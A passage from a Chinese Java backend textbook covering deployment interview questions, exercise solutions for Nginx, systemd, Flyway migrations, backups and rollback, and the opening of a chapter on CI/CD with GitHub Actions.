**参考答案：** 先止血再修复。代码： `rollback.sh` 把 current 链接切回上一个版本并等 readiness 通过，容器 化时换回上一个镜像标签。配置：配置在 Git 中有版本，环境文件改前有备份。数据库是关键：我们要求迁移 向后兼容（只加不删，改名和删除按扩展—收缩分版本完成），回滚代码时数据库不动，旧代码直接运行在 新结构上，Flyway 只会提示数据库版本更新。真发布了不兼容的迁移，只能向前修复，或评估数据损失后从 发布前的备份恢复。之后复盘并更新检查清单。

**考察点：** 是否有可执行的方案，是否意识到数据库是回滚中最难的部分。

**Q10. 生产环境的 JVM 参数你会怎么设置？为什么？**

**参考答案：** 以 2 核 4 GB 的专用服务器为例： `-Xms` 等于 `-Xmx` ，取 1～2 GB，避免运行时扩缩容并给堆外内 存和操作系统留余量； `-XX:+HeapDumpOnOutOfMemoryError` 加 `HeapDumpPath` 保留现场， - `XX:+ExitOnOutOfMemoryError` 让 systemd 重启； `-Xlog:gc*` 写文件并限制个数和大小； - `Duser.timezone=UTC` 、 `-Dfile.encoding=UTF-8` 。容器中用 `-XX:MaxRAMPercentage=75.0` 。启动后用 `jcmd` `VM.flags` 确认，并留意 `JDK_JAVA_OPTIONS` 。

**考察点：** 是否知道每个参数为什么存在，以及堆外内存和验证方法。

**Q11. 你们怎么做数据库备份？怎么证明备份是可用的？**

**参考答案：** cron 每天执行备份脚本：只读的备份账号，密码放在权限 600 的选项文件中； `mysqldump --`

`single-transaction` 加 gzip，写完校验再改名，保留 14 天并上传到异地； `pipefail` 保证失败时不留半成 品，并监控“26 小时内没有新备份”。证明可用的唯一方法是恢复演练：定期把最新备份恢复到新库、核对 数据、让应用连上去跑一遍，记录恢复耗时与 RTO 对比。需要更小的 RPO 时配合 binlog 做按时间点恢复。 **考察点：** 是否有完整的备份链路，以及“演练”意识。

### 场景 Scenario

**Q12. 用户反馈上传商品图片失败，返回 413，你怎么排查？**

**参考答案：** 先判断 413 是谁返回的：带 `nginx` 字样的 HTML 页面、访问日志中没有上游地址、错误日志有

`client intended to send too large body` ，是 Nginx 的 `client_max_body_size` （默认 1 MB）；应用日志 有 `MaxUploadSizeExceededException` ，是 `spring.servlet.multipart` 的限制（默认 1 MB）。两层都要调 整，Nginx 略大于应用，超限由应用返回统一错误；改完先 `nginx -t` 再 reload。前面还有负载均衡或 CDN 时也要检查它们的限制。

**考察点：** 能否沿请求链路逐层定位，是否知道两层的默认值。

**Q13. 新版本上线后，订单的付款时间比下单时间晚了 8 小时，可能是什么原因？**

**参考答案：** 时区不统一。 `created_at` 由数据库 `CURRENT_TIMESTAMP` 生成，用数据库会话时区（如 UTC）；

`paid_at` 由 `LocalDateTime.now()` 生成，用 JVM 默认时区，而它来自操作系统，国内云服务器通常是

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

`Asia/Shanghai` 。新版本可能换了服务器或换成了容器。比较 `ZoneId.systemDefault()` 、 `@@session.time_zone` 和 JDBC 的 `serverTimezone` ，看启动日志时间戳的后缀。统一用 UTC： - `Duser.timezone=UTC` 、 `serverTimezone=UTC` 、数据库 `default-time-zone='+00:00'` ，展示时再转换；已写错 的数据用脚本修正。

**考察点：** 是否理解 `LocalDateTime` 没有时区以及 JVM 默认时区的来源。

**Q14. 应用在本地运行正常，部署到云服务器后浏览器访问一直超时，你怎么排查？** **参考答案：** 从里往外逐层确认：应用是否在运行、profile 是否是 prod（ `systemctl status` 、 `journalctl` ）；监听地址（ `ss -tlnp` ，只监听 127.0.0.1 是正常的）；在服务器上分别 curl 应用和 Nginx； 服务器防火墙；云安全组（从外部用 `nc -zv` 测 443，“超时”而非“拒绝”通常意味着数据包被丢弃）； DNS 是否指向这台服务器。哪一层第一次失败，问题就在哪一层。

**考察点：** 是否有系统化的分层排查思路，能否区分“超时”与“拒绝”。

### 52.19 本章小结

- **全景**：制品链路是源码 → 构建 → jar → 版本目录 → JVM → 进程；请求链路是 DNS → 安全组与防火墙 → Nginx → 只监听本机的应用 → 数据库与中间件。排查时先判断问题在哪一环。
- **环境与配置**：各环境隔离，同一个 jar 逐级晋升，staging 用 `prod` profile 彩排。 `application-prod.yml` 只写差异且不含秘密，环境变量（ `SPRING_PROFILES_ACTIVE` 、 `SPRING_DATASOURCE_URL` ）覆盖配置，密码 来自环境文件、configtree 或密钥服务。解析不了的占位符会被原样使用，必需的变量要在部署前检查。
- **数据库**：应用账号只有增删改查权限，迁移账号单独给 Flyway。Flyway 按 `V`版本`__`描述`.sql` 顺序执行并 记入 `flyway_schema_history` ，已执行的脚本不能修改（checksum 校验），生产库结构不能手工修改。 MySQL 的 DDL 不能回滚，迁移失败要清理后 repair。迁移要向后兼容，破坏性变更用扩展—收缩分几个 版本完成。
- **JVM**： `-Xms` 等于 `-Xmx` 并给堆外内存留余量；GC 日志用 `utctime` 并限制文件大小；OOM 时转储堆并 退出，由 systemd 重启； `-Duser.timezone=UTC` 消除 8 小时时差；JDK 18 起默认字符集已是 UTF-8。启 动后用 `jcmd` 和诊断接口确认参数生效。
- **进程与日志**：生产用 systemd 托管：专用用户、环境文件、 `SuccessExitStatus=143` 、 `TimeoutStopSec` 大于优雅停机时间、 `Restart=on-failure` 。日志写文件并设置滚动和总量上限，控制台只把 WARN 以上 交给 journald，规模变大后用 ELK 或 Loki。
- **Nginx**：负责统一入口、HTTPS 终止、负载均衡、静态资源与压缩、安全收口和缓冲慢客户端。 `proxy_pass` 带不带 / 行为不同；必须设置 `Host` 和转发头，应用用 `native` 并严格限定受信任代理；上 传有 Nginx 与 Spring 两道上限；502 是拿不到有效响应，504 是等待超时而后端可能已成功；GET 会被 自动重试；改配置先 `nginx -t` 再 reload。
- **HTTPS 与服务器**：A 记录指向公网 IP，certbot 申请 Let's Encrypt 证书并自动续期，HTTP 跳转 HTTPS。安全组只开放 22、80、443，SSH 只允许密钥登录，应用与管理端口只监听本机。
- **发布与回滚**：版本目录加 `current` 链接，健康检查失败自动回滚；蓝绿瞬间切换，滚动逐个替换，金丝雀 先放少量流量。回滚覆盖代码、配置、数据库、数据四个层面，先止血再修复。
- **停机、健康检查与备份**：优雅停机拒绝新连接、等待进行中的请求，超时则中断；readiness 包含数据 库，liveness 只反映进程自身。上线前逐项核对清单； `mysqldump` 备份要校验、保留、异地存放并定期演

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

练恢复。

**知识连接** **本章知识的后续应用**

- 第 53 章：把构建、测试、打包、调用 `deploy.sh` 的过程交给 GitHub Actions，实现合并即发布， 并在流水线中加入密钥扫描与 prod profile 启动检查。
- 第 54 章：在本章的 liveness、readiness 基础上接入 Prometheus 指标与告警，监控 5xx 比例、延 迟、连接池、磁盘、证书到期和备份任务。
- 第 57 章：用异步任务与幂等键解决 504 后的重复提交；第 59 章：通过压测确定线程池、连接池和 JVM 参数。
- 第 58 章：微服务的网关与服务发现，是本章反向代理和负载均衡思想的延伸；第 61 章：排障手册 会反复用到本章的命令与日志位置。
- 第 65 章：LearnHub 综合项目的容器化与部署上线，第 66、67 章：在简历和面试中讲清“项目是 怎么部署的”。

### 52.20 掌握检查清单（Mastery Checklist）

我能不看资料画出从源代码到线上服务的制品链路与请求链路，并说出每一环出错时的典型现象和查看位 置。

我能为一个 Spring Boot 项目编写不含任何秘密的 `application-prod.yml` ，并用环境变量完成 profile、 库地址和密码的注入。

我能解释“解析不了的占位符被原样使用”的现象，并设计启动前的配置检查。 我能用 Flyway 编写迁移脚本、读懂 `flyway_schema_history` ，并独立处理 checksum 不一致和迁移执行

一半失败两种故障。 我能用扩展—收缩的方式设计一次列改名，保证每个版本都可以回滚到上一个版本。 我能为一台给定配置的服务器写出 JVM 启动参数，说明每个参数的作用，并用 `jcmd` 确认它们生效。 我能写出 systemd 单元文件，解释 `SuccessExitStatus=143` 、 `TimeoutStopSec` 、 `Restart` 的含义，并用

`systemctl` 、 `journalctl` 管理和排查服务。 我能配置 Nginx 反向代理，正确传递转发头，并说清 `native` 与 `framework` 两种策略在伪造 `X-`

`Forwarded-For` 时的区别。 我能在 5 分钟内根据响应体、访问日志和错误日志判断一个 413、502 或 504 是由谁产生的、原因是什

么。 我能为一台新云服务器配置安全组、防火墙和 SSH 密钥登录，并且不把自己锁在门外。 我能编写带健康检查和自动回滚的部署脚本，并解释蓝绿部署、滚动更新、金丝雀发布的适用场景。 我能演示优雅停机与 `kill -9` 的区别，并说明 liveness 与 readiness 各自应该包含什么。 我能用 `mysqldump` 完成备份，并完成一次恢复演练、记录恢复耗时。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 52.21 练习答案与解析

**练习 52-1 解答**　制品链路：源代码（Git）→ Maven 构建（编译、测试、打包）→ jar 制品 → 上传到服务 器的版本目录 → JVM 按启动参数运行 → 由 systemd 托管的应用进程。请求链路：DNS 解析 → 云安全组 与服务器防火墙 → Nginx（TLS、路由、限制）→ 只监听本机的应用 → MySQL、Redis、RabbitMQ。“页 面打不开”时先看现象属于哪一类：域名解析失败查 DNS（ `dig` ）；连接超时多半是安全组或防火墙丢包 （从外部 `nc -zv` 测 443）；连接被拒绝说明到了服务器但没有进程监听；拿到 Nginx 的 502/504 页面就看 错误日志中的 `upstream` ，再在服务器上直接 curl 应用、看 `systemctl status` 和应用日志；拿到应用返回的 4xx/5xx JSON，问题就在应用和它的依赖里。每一层都用具体命令得出“通”或“不通”的结论。 **练习 52-2 解答**　`server.address` 、转发头、日志路径、连接池参数这些只写在 `application-prod.yml` 中 的配置，只有激活 `prod` 时才会被加载；staging 不用 prod profile，它们就会在生产中第一次被加载。

52.3.1 节 `connection-timeout: 3s` 的绑定失败就是例子。staging 用同样的 profile、只替换地址和密钥，这 类问题就会在彩排中暴露。“一次构建，逐级晋升”保证上线的正是测试过的那个 jar：重新构建可能引入新 的提交、不同的依赖版本或不同的构建环境；同时，版本号与制品一一对应，便于追溯和回滚。 **练习 52-3 解答**　`checksum` 是脚本内容的 CRC32 校验值，执行迁移时写入历史表，以后每次启动 Flyway 都会重新计算本地脚本的校验值并与之比较，用来发现“已经执行过的脚本被改过”。不能修改的原因是：数 据库的真实结构是按旧内容建出来的，修改脚本不会改变已经发生的事实，只会让脚本描述与真实结构不一 致，让新环境与老环境产生差异；所以 Flyway 宁可拒绝启动（笔者实验中连只改一行注释也会失败）。正确 做法是把 V1 恢复原样，新增一个迁移：

`V4__widen_users_username.sql` **SQL** `ALTER TABLE users MODIFY username VARCHAR`(`64`) `NOT NULL`;

放宽长度是向后兼容的，旧代码不受影响。还要注意执行代价：笔者在 MySQL 8.4 上用 `ALGORITHM=INPLACE,` `LOCK=NONE` 执行这条语句，真实报错为 `ERROR 1846 (0A000) at line 1: ALGORITHM=INPLACE is not` `supported. Reason: Cannot change column type INPLACE. Try ALGORITHM=COPY.` ，而改为 `VARCHAR(63)` 可以 原地完成。原因是 utf8mb4 下每个字符最多 4 字节，64 个字符超过了 255 字节，长度前缀要从 1 字节变成 2 字节，MySQL 只能复制整张表。大表上这类变更要安排在低峰期，或使用在线变更工具。 **练习 52-4 解答**　`native` 由 Tomcat 的 `RemoteIpValve` 处理：只有直接连过来的对端属于 `internal-` `proxies` （或 `trusted-proxies` ）时才处理转发头，并从 `X-Forwarded-For` 的最右边往左跳过受信任的代理， 第一个不受信任的地址就是客户端，同时按 `X-Forwarded-Proto` 、 `X-Forwarded-Port` 设置协议和端口。受信 任范围过大时它会被骗：默认值信任所有内网与回环地址，如果客户端本身来自这些网段（办公网、VPN、 同一 VPC），或者能绕过 Nginx 直连应用端口，伪造的地址就会被采纳。 `framework` 由 Spring 的 `ForwardedHeaderFilter` 处理，支持标准的 `Forwarded` 头，但不检查请求是否来自受信任的代理，并直接取 `X-Forwarded-For` 的第一个值，只要代理保留了客户端自带的值（ `$proxy_add_x_forwarded_for` ）就会被骗 （52.9.4 节的实验）。防范：最外层 Nginx 用 `$remote_addr` 覆盖该头， `internal-proxies` 只写真实代理的 地址，应用端口只监听本机。

**练习 52-5 解答**　liveness 回答“进程是否还能继续运行”，失败的处理是重启；readiness 回答“现在能否 接收流量”，失败的处理是暂时不再分配请求，恢复后自动重新接入。数据库不可用时，重启应用解决不了问 题，反而会让所有实例同时重启、重新建立连接池，形成重启风暴，把几秒钟的数据库抖动放大成全站宕机；

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

而把数据库放进 readiness，实例会暂时退出负载均衡，数据库恢复后自动就绪。部署时也是如此：52.13.3 节中，应用账号密码错误时 readiness 返回 503、liveness 返回 200，部署脚本据此判定发布失败并回滚。 **练习 52-6 解答**　proxy\_pass 后面带了 URI 部分 / ，Nginx 会用它替换 location 匹配到的前缀 /api/ ， 后端收到的路径是 /products/1 。配置中没有设置 Host ，Nginx 默认发送 $proxy\_host ，也就是 minimall\_backend 。Tomcat 校验 Host 时发现下划线，直接返回 400（日志： The host \[minimall\_backend\] is not valid ），请求根本到不了 Spring；即使补上了 Host ，路径 /products/1 也不 存在，会得到 404。两个现象笔者都在 52.9.3 节复现过。修正：

**Nginx**

location /api/ { proxy\_pass http://minimall\_backend; _# 不带 URI，原样转发_

 proxy\_set\_header Host $host; _# ……X-Real-IP、X-Forwarded-For、X-Forwarded-Proto 等其余转发头_

}

**练习 52-7 解答**　三个问题。（1） ${JAVA\_OPTS} 会被 systemd 替换成**一个**参数，JVM 收到的是一个叫 - Xms1g -Xmx1g -Duser.timezone=UTC 的参数，报 Invalid initial heap size: ... 后退出； Restart=always 让它不断重启，直到触发启动频率限制进入 failed 。改为 $JAVA\_OPTS 。（2） TimeoutStopSec=10 小于 Spring 默认的优雅停机等待 30 秒，停止或重启服务时，10 秒后 systemd 发送 SIGKILL ，耗时较长的请求 被中断，优雅停机形同虚设。改为 45 秒左右。（3）缺少 SuccessExitStatus=143 ：JVM 收到 SIGTERM 后 以 143 退出，systemd 会把每次正常停止记为失败， systemctl status 显示 failed ，监控也会误报。另 外， Restart=always 会在进程主动正常退出后也重启它，一般用 Restart=on-failure 更符合预期。 **练习 52-8 解答**　应用能启动，但 readiness 返回 503，访问数据库的接口返回 500。环境变量的优先级高 于 configtree， ${DB\_PASSWORD} 解析到的是作废的旧值；连接池懒初始化，启动阶段只有 Flyway 用自己的 账号连库，所以启动成功，第一次访问数据库时才报 Access denied 。52.3.3 节的实验得到了同样的结果。 处理：找出并删除残留的变量（检查环境文件、 /etc/environment 、单元文件中的 Environment= ； sudo cat /proc/\<PID\>/environ \| tr '\\0' '\\n' \| cut -d= -f1 可以只列出进程拿到的变量名），然后重启。预防：同 一个秘密只保留一个来源。

**练习 52-9 解答**　proxy\_set\_header 有一条容易踩的继承规则：当前层级只要定义了任何一条 proxy\_set\_header ，就**完全不继承**上一层的；新加的 location 也不会继承旁边 location 中的设置。所以 先把公共的代理设置提到 server 层，各 location 只写自己的差异（笔者把下面的配置交给 Nginx 1.30.6 验证： nginx -t 通过；从 127.0.0.1 访问 /api/admin/users 返回 403；普通接口返回 200，诊断接口显示 转发头照常生效）：

**Nginx**

server { _# ……listen、ssl、client\_max\_body\_size 等同前_

 proxy\_http\_version 1.1; proxy\_set\_header Connection "";

 proxy\_set\_header Host $host; proxy\_set\_header X-Real-IP $remote\_addr;

 proxy\_set\_header X-Forwarded-For $remote\_addr; proxy\_set\_header X-Forwarded-Proto $scheme;

| proxy\_connect\_timeout | 3s; |
| --- | ---: |
| proxy\_send\_timeout | 30s; |
| proxy\_read\_timeout | 30s; |

 location /api/ {

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

 proxy\_pass http://minimall\_backend; }

 location /api/admin/ { _# 更长的前缀，优先于 /api/_ allow 10.0.0.0/8;

 deny all; _# 其他来源返回 403_ proxy\_pass http://minimall\_backend;

 } location = /api/reports/export { _# 精确匹配_

 proxy\_pass http://minimall\_backend; proxy\_read\_timeout 120s; _# 只覆盖这一项_

 } }

如果 Nginx 前面还有负载均衡， allow / deny 判断的 $remote\_addr 是负载均衡的地址，需要先用 realip 模 块还原客户端地址。IP 白名单只是第一道防线，管理接口本身仍然要做权限校验（第 42 章）。 **练习 52-10 解答**　思路是逐个检查必需的键是否以 键=非空值 的形式出现，收集缺少的键，一次性报告，并 且在复制文件、切换链接之前调用。配套工程的 deploy.sh 已经包含这个函数：

**Shell**

ENV\_FILE=${ENV\_FILE:-/etc/minimall/minimall.env} REQUIRED\_KEYS=(SPRING\_PROFILES\_ACTIVE DB\_PASSWORD FLYWAY\_PASSWORD)

check\_env\_file() { local key missing=()

 \[\[ -r "$ENV\_FILE" \]\] \|\| { log "cannot read $ENV\_FILE"; exit 1; } for key in "${REQUIRED\_KEYS\[@\]}"; do

 grep -Eq "^${key}=.+" "$ENV\_FILE" \|\| missing+=("$key") done

 if ((${#missing\[@\]} \> 0)); then log "missing or empty keys in $ENV\_FILE: ${missing\[\*\]}"

 exit 1 fi

} _# main 中：参数检查之后、mkdir/cp 之前调用 check\_env\_file_

笔者用一个 DB\_PASSWORD= 为空、 FLYWAY\_PASSWORD 被注释掉的文件测试，真实输出为 missing or empty keys in envcheck/bad.env: DB\_PASSWORD FLYWAY\_PASSWORD ，脚本以 1 退出， releases/ 中没有创建新目 录；换成完整的文件后发布正常完成。函数只用 grep -q 判断，不输出任何值，日志里不会出现密码。脚本 需要 root 权限运行，因为环境文件只有 root 可读。

### 练习 52-11 解答　分四个版本，每个版本的代码都能在“上一个版本的数据库结构”和“本版本的数据库结 构”上运行：

| **版本** | **迁移** | **代码** |
| --- | --- | --- |
| 1.1 扩展 | V5\_\_add\_users\_mobile.sql 、 V6\_\_backfill\_users\_mobile.sql | 同时写 phone 和 mobile ，读 phone |
| 1.2 切换读 | V7\_\_backfill\_users\_mobile\_again.sql | 读 mobile ，仍然双写 |
| 1.3 停写旧列 | 无 | 只读写 mobile |
| 1.4 收缩 | V8\_\_drop\_users\_phone.sql | 不变 |

**SQL**

_-- V5\_\_add\_users\_mobile.sql_ ALTER TABLE users ADD COLUMN mobile VARCHAR(20) NULL AFTER phone;

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线 `-- V6__backfill_users_mobile.sql`_（_` V7  `_内容相同，再同步一次滚动发布期间旧版本写过的行）_

```
UPDATE users SET mobile = phone WHERE NOT (mobile <=> phone);-- V8__drop_users_phone.sql
ALTER TABLE users DROP COLUMN phone;
```

DDL 与数据回填分成不同的脚本，符合“一个脚本只做一件事”。V7 再回填一次，是因为 1.1 滚动发布期间 仍有 1.0 的实例只写 `phone` ：它们既会新增只有 `phone` 的行，也会修改或清空已经回填过的行的 `phone` 。所 以回填条件不能只写 `mobile IS NULL` ， `<=>` 是 MySQL 中 NULL 安全的等于， `NOT (mobile <=> phone)` 会 同步所有两列不一致的行。笔者在 MySQL 8.4 上模拟过这个过程：只按 `mobile IS NULL` 回填时，被 1.0 改 过手机号的行， `mobile` 仍是旧号码。删列放在 1.4 而不是 1.3，是因为 1.3 滚动发布时 1.2 的实例还在写 `phone` ，这时删列会让它们报错。每一步都可以回滚到上一个版本；跨越多个版本回滚（例如从 1.3 直接退回 1.1）时，1.3 期间写入的手机号只在 `mobile` 中，需要先反向回填。大表的回填要分批执行，避免长事务和 锁等待（第 23、38 章）。

**练习 52-12 解答**　导出需要 47 秒，超过了 `proxy_read_timeout 30s` ，Nginx 在第 30 秒返回 504，后端却 继续执行到成功；同事以为失败而重试，又触发了两次导出。 `upstream` 有多个实例时， `proxy_next_upstream` 默认包含 `timeout` ，Nginx 还会把这个 GET 交给另一个实例重新执行。修复分三层。 止血：只为这个接口放宽超时，并关闭超时重试：

**Nginx**

```
location = /api/reports/export {
    proxy_pass http://minimall_backend;
```

 `proxy_read_timeout` `120s`; `proxy_next_upstream` `error`; _# 只在出错（连不上、连接被重置）时换实例，超时不重试_ }

根治：改成异步任务， `POST /api/reports/exports` 立即返回 202 和任务地址，后台生成文件，同一月份的 任务进行中时直接返回已有任务（第 57 章）。同时优化查询本身（第 24、59 章），并按“客户端超时 \> Nginx 超时 \> 应用内部调用超时”核对整条链路。

**练习 52-13 解答**　`validate-on-migrate: false` 关闭的是迁移前的全部校验，不只是这一个脚本：被修改的 脚本、本地缺失的脚本都不再报错（笔者实测两种情况都直接显示 `Schema ... is up to date` ；只有历史表 中的失败记录仍会被 migrate 拦下，例如 52.4.8 节的 V4 会报 `contains a failed migration to version 4` ! ），问题被藏起来，各环境的结构悄悄分叉，直到某次迁移在生产冲突才爆发，相当于为了不听报警声而拆 掉烟雾报警器。正确做法是用 `git checkout <`上一个提交`> --` `src/main/resources/db/migration/V2__add_products_merchant_id.sql` 恢复原样并重新打包。如果确实只改 了注释又想保留，就要在每一个执行过 V2 的环境中执行 `repair` ，协调成本高，通常不值得。预防：CI 中检 查已合入主分支的迁移文件是否被修改（第 53 章）。

**练习 52-14 解答**　`/opt/minimall/current` 已经是一个指向 `releases/1.0.0` 目录的符号链接。 ` ln -s  `目标 链接名 发现“链接名”是一个（指向）目录时，会把新链接创建在这个目录**里面**，于是得到了 `/opt/minimall/releases/1.0.0/1.0.1` ， `current` 本身没有任何变化，重启后运行的仍然是 1.0.0。正确的命 令（示例）：

**Shell**

`sudo` ` rm /opt/minimall/releases/1.0.0/1.0.1                          `_# 清理误建的链接_ `sudo` ` ln -sfn /opt/minimall/releases/1.0.1 /opt/minimall/current     ``# -n`_：不跟随已有的链接_ `sudo systemctl restart minimall`

` curl -s http://127.0.0.1:8081/actuator/info                         `_# 确认版本_

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

`-f` 表示覆盖已有的链接， `-n` 表示当“链接名”本身是指向目录的符号链接时，把它当作普通文件处理而不 是进入目录。更好的做法是使用 `deploy.sh` ：它用“临时链接 + `mv -T` ”原子地切换，并在发布后自动检查 健康状态。无论哪种方式，发布后都要用 `/actuator/info` 确认版本号，不要只凭“命令没报错”。 **练习 52-15 解答**　要点：（1）WSL2 需要在 `/etc/wsl.conf` 的 `[boot]` 下设置 `systemd=true` ，执行 `wsl` `--shutdown` 后才能使用 systemd，虚拟机没有这个问题。（2）按 52.11.4 节安装、建用户和目录、复制脚 本， `systemctl enable --now minimall` 后在 `journalctl -u minimall -f` 中看到 Flyway 迁移和 `Started` `MiniMallApplication` 。（3）删除 `sites-enabled/default` ，部署 HTTP 版配置， `nginx -t` 后 reload。 （4）本地能执行的清单项：profile 与库地址、仓库无明文密码、 `ss -tlnp` 只监听本机、 `/actuator/` 返回 404、日志滚动、 `jcmd` 核对参数、 `releases/` 保留上一个版本、备份文件存在。常见问 题： `/var/log/minimall` 属主不对（用 `LogsDirectory=` 可以避免）；环境文件带 `export` 前缀（systemd 会忽略这一行）或 Windows 换行符（用 `sed -i 's/\r$//'` 清理）；改了单元文件忘记 `daemon-reload` 。 **练习 52-16 解答**　步骤：（1）运行 `backup-mysql.sh` ， `gzip -t` 校验；（2）记录关键表的行数和几条抽样 数据，再模拟误删；（3）开始计时，新建 `minimall_restore` ， ` zcat  `备份`  | mysql minimall_restore ` ； （4）核对行数、抽样数据和 `flyway_schema_history` ；（5）用 `INSERT ... SELECT` 补回误删的数据，停止 计时；（6）让应用连接恢复库启动一次，Flyway 应显示 `Schema ... is up to date` 。报告写明时间线、总 耗时与 RTO 的比较、数据丢失窗口（备份到误删之间的变更）、发现的问题（如恢复账号缺少 `CREATE` 权 限、备份要先从异地下载）和改进项（如增加 binlog 备份、把演练脚本化）。笔者在验证库上的演练中，导 入耗时 0.61 秒，12 行商品全部补回。

## Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

**PHASE 8 · DEVOPS & DEPLOYMENT · 运维与部署**

**第 53 章**

# CI/CD 与 GitHub Actions

_Chapter 53 · CI/CD with GitHub Actions_

**本章学习目标**

- 解释持续集成（CI）、持续交付与持续部署（CD）分别解决什么问题，并能判断一个团队的自动化 做到了哪一步。
- 设计一条 Build → Test → Package → Scan → Deploy 的流水线，说清每个阶段的输入、产物，以 及“失败即停止”的理由。
- 说出 GitHub Actions 中 Workflow、Event、Job、Step、Runner、Action、Secret、Artifact、 Environment 的含义与关系，逐行读懂 `.github/workflows/ci.yml` 。
- 编写“提交即测试”的工作流，用 `services` 启动 MySQL 运行集成测试，并在提交前用 actionlint 找出工作流中的错误。
- 编写“合并即构建镜像”的工作流，正确配置 `permissions` 与镜像标签，把镜像推送到 GHCR。
- 编写“一键部署”的工作流：通过 SSH 调用服务器上的部署脚本，安全地管理 Secrets，并用 Environment 加上人工审批。
- 用分支保护与必需检查让“main 始终可发布”成为强制规则，用 JaCoCo、Checkstyle、 SpotBugs、Dependabot 搭建质量门禁。
- 独立排查工作流不触发、本地通过而 CI 失败、推送 GHCR 返回 403、fork 的 PR 拿不到 Secrets 等 典型故障。

**知识连接** **本章在路线图中的位置**

- **前置知识**：第 17 章（Feature Branch 工作流、Pull Request、Code Review、tag）；第 18 章 （Maven 生命周期、surefire 的命名规则、Maven Wrapper）；第 48–49 章（单元测试、切片测 试、Testcontainers、测试金字塔）；第 50 章（Linux 与 SSH 密钥登录）；第 51 章（Dockerfile 与镜像）；第 52 章（服务器部署、健康检查与回滚）。
- **本章解决的问题**：代码怎样从“我电脑上能跑”走到“每次提交都被自动验证、每次合并都产出可部 署的镜像、点一下按钮就能安全上线”；中间每一段自动化怎样设计，出了问题怎样排查。
- **后续应用**：第 54 章在部署之后用 Actuator 与监控确认服务真的健康；第 55 章的代码质量要求在 本章的 PR 检查中自动执行；第 61 章的线上故障处理流程用本章的部署记录与镜像标签回答“最近 发布了什么”；第 62–65 章 LearnHub 综合项目沿用本章的流水线（ 配套源

码`/learnhub/.github/workflows/ci.yml` ）；第 66 章把带着绿色 CI 记录的仓库作为求职作品集。

本章的全部示例都来自配套工程 配套源码/章节示例`/ch53-github-actions/` ：一个最小但完整的 MiniMall Spring Boot 3.5.16 工程，带有本章写出的所有工作流文件。工作流文件全部经过 actionlint 1.7.12 校验，

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

工作流中执行的 Maven 命令都在笔者的机器上真实运行过（标注“运行结果”）。GitHub 网页上的运行界 面、PR 检查、GHCR 推送等需要真实 GitHub 仓库的部分，按 GitHub 官方文档描述，并在文中明确标注。

### 53.1 CI 与 CD：它们解决什么问题 MUST KNOW

### 53.1.1 没有 CI 的团队：一次“集成地狱” MUST KNOW

设想 MiniMall 团队有四名开发者，约定每两周发布一次。每个人在自己的分支上埋头开发两周，周五下午才 把分支合进 `main` ，晚上发布。那个周五通常是这样度过的：

1. **合并冲突成片出现**。Alice 重构了 `OrderService` ，Bob 在旧的 `OrderService` 上加了取消订单逻辑，两周

的改动互相覆盖，解决冲突花了两个小时（第 17 章）。

2. **合并后编译不过**。冲突解决完，Carol 修改的 `ProductResponse` 少了一个字段，Dave 的代码还在用它。
3. **测试没人跑**。有人本地跳过了测试（ `-DskipTests` ），有人的测试依赖自己电脑上的数据库数据，合并后

一跑就失败，没人说得清是谁弄坏的。

4. **打包靠某个人的电脑**。负责发布的同事在自己的工作区执行 `mvn package` ，工作区里恰好有一处没提交的 调试代码，被打进了生产 JAR。
5. **上线靠手工**。 `scp` 上传、SSH 登录、停旧进程、启新进程，十几个步骤中有一步忘了切换配置文件，线上 连到了测试库。

这种“攒了很久一次性合并、合并后问题集中爆发”的局面，叫做**集成地狱（Integration Hell）**。它的根源

有四个：**集成太晚**，问题越积越多；**验证靠人**，总有人忘；**构建环境不一致**，每个人的电脑都不一样；**发布靠** **手工**，步骤多、易出错、出了事无法追溯“线上到底跑的是哪次提交”。

### 53.1.2 持续集成（Continuous Integration，CI） MUST KNOW

**持续集成（Continuous Integration，CI）** 是一种开发实践：团队成员频繁地（至少每天一次）把小批量的 修改合入主干，**每一次合入都由自动化系统在干净的环境中构建并运行测试**，几分钟内把结果反馈给提交者； 构建一旦失败，修复它就是团队的最高优先级。

注意这个定义里有三个缺一不可的要素：

- **频繁、小批量地合入**。两周合并一次，即使有自动化测试，也还是集成地狱。第 17 章“PR 越小越好”的 理由在这里同样成立。
- **自动构建与测试**。不依赖任何人的自觉，也不依赖任何人的电脑，每次都在一台全新的机器上从源码开始 构建。
- **快速反馈与立即修复**。几分钟内知道结果，失败的构建不能放着过夜，否则后面的人都在一个坏掉的基础 上继续开发。

**通俗理解** **工厂流水线上的质检工位**

没有质检工位的工厂，等整批产品装箱运到仓库，才发现某个零件从第一件开始就装反了，整批返工。

有了质检工位，每个零件装上去都立刻被检查，装反了马上停线、马上纠正，损失只有一个零件。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

回到技术上：CI 系统就是这个质检工位，“零件”是每一次提交，“检查”是编译、代码规范检查和自 动化测试。它不能保证产品没有缺陷，但能让**测试和检查覆盖到的那些缺陷在进入主干的那一刻就被拦** **下**，而不是在发布当晚集中爆发。

### 53.1.3 持续交付与持续部署（CD） MUST KNOW

CI 解决了“合进来的代码是不是好的”，接下来的问题是“好的代码怎样到达用户手里”。CD 有两种含义，

面试中经常被追问区别：

- **持续交付（Continuous Delivery）**：每一次通过流水线的提交，都会自动产出一个**随时可以发布**的制品 （例如一个打好标签的 Docker 镜像），并能自动部署到测试或预发布环境；**是否发布到生产、什么时候** **发布，由人决定**，发布本身只需要点一下按钮或批准一次。
- **持续部署（Continuous Deployment）**：再进一步，通过流水线的每一次提交都**自动部署到生产环境**， 中间没有人工审批。

| **对比项** | **持续集成** | **持续交付** | **持续部署** |
| --- | --- | --- | --- |
| 自动化到哪一步 | 构建与测试 | 产出可发布制品，部署到预发布 | 一直部署到生产 |
| 上线是否需要人 | 手工发布 | 人工批准或一键发布 | 完全不需要 |
| 对测试与监控的要求 | 有自动化测试 | 测试可靠，部署可重复 | 测试、监控、自动回滚都要很强 |
| 典型场景 | 所有团队的起点 | 大多数企业后端 | 互联网产品、发布极频繁的团队 |

**开发者**

